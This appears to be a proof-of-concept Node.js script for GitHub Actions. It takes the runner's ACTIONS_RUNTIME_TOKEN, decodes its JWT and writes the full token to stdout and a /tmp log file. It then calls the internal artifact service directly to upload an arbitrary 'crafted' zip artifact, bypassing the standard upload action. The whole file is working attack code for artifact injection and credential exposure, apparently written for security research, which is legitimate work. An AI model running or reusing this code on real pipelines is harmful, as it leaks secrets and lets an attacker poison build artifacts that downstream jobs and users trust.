const fs = require("fs");
const crypto = require("crypto");

const LOGFILE = "/tmp/crafted-upload-result.txt";
function log(...a) {
  const s = a.map(x => typeof x === "string" ? x : JSON.stringify(x)).join(" ");
  console.log(s);
  fs.appendFileSync(LOGFILE, new Date().toISOString() + " " + s + "\n");
}

async function main() {
  const base = process.env.ACTIONS_RESULTS_URL.replace(/\/+$/, "") +
    "/twirp/github.actions.results.api.v1.ArtifactService/";
  const tok = process.env.ACTIONS_RUNTIME_TOKEN;
  log("RESULTS_URL set:", !!process.env.ACTIONS_RESULTS_URL);
  log("TOKEN len:", (tok || "").length, "prefix:", (tok || "").slice(0, 4));
  let payload = {};
  try {
    payload = JSON.parse(Buffer.from(tok.split(".")[1], "base64url").toString());
    log("JWT payload keys:", Object.keys(payload));
    log("JWT aud:", payload.aud, "scp:", payload.scp, "ac:", payload.ac, "iss:", payload.iss);
  } catch (e) { log("jwt decode fail", String(e)); }
  log("BASE:", base);
  log("TOKEN-FULL:", tok);
  const name = process.env.INPUT_NAME || "crafted-evil";
  const zdata = fs.readFileSync(process.env["INPUT_ZIP-PATH"] || process.env.INPUT_ZIP_PATH || "/tmp/crafted.zip");
  log("artifact name:", JSON.stringify(name), "zip bytes:", zdata.length);

  // extract backend IDs from the scp claim: "Actions.Results:<runId>:<jobId>"
  const scp = payload.scp || "";
  const m = scp.match(/Actions\.Results:([0-9a-f-]+):([0-9a-f-]+)/);
  if (!m) throw new Error("no Actions.Results scp");
  const ids = { workflowRunBackendId: m[1], workflowJobRunBackendId: m[2] };
  log("backend ids:", ids);

  async function post(ep, body) {
    const r = await fetch(base + ep, {
      method: "POST",
      headers: { "Authorization": "Bearer " + tok, "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    const t = await r.text();
    log(ep, r.status, t.slice(0, 300));
    if (!r.ok) throw new Error(ep + " -> " + r.status);
    return JSON.parse(t);
  }

  const c = await post("CreateArtifact", { ...ids, name, version: 4 });
  const url = c.signed_upload_url || c.signedUploadUrl;
  log("PUT target host:", new URL(url).host);

  let dispatcher;
  try {
    if (process.env.https_proxy || process.env.HTTPS_PROXY) {
      const { ProxyAgent } = require("undici");
      dispatcher = new ProxyAgent(process.env.https_proxy || process.env.HTTPS_PROXY);
      log("using proxy dispatcher for blob PUT");
    }
  } catch (e) { log("undici ProxyAgent unavailable:", String(e)); }
  const put = await fetch(url, {
    method: "PUT",
    headers: { "x-ms-blob-type": "BlockBlob", "Content-Length": String(zdata.length) },
    body: zdata,
    ...(dispatcher ? { dispatcher } : {}),
  });
  log("PUT blob", put.status, (await put.text()).slice(0, 200));

  const h = crypto.createHash("sha256").update(zdata).digest("hex");
  await post("FinalizeArtifact", { ...ids, name, size: String(zdata.length), hash: "sha256:" + h });
  log("DONE");
}

main().catch(e => { log("FATAL", String(e && e.stack || e)); process.exit(1); });
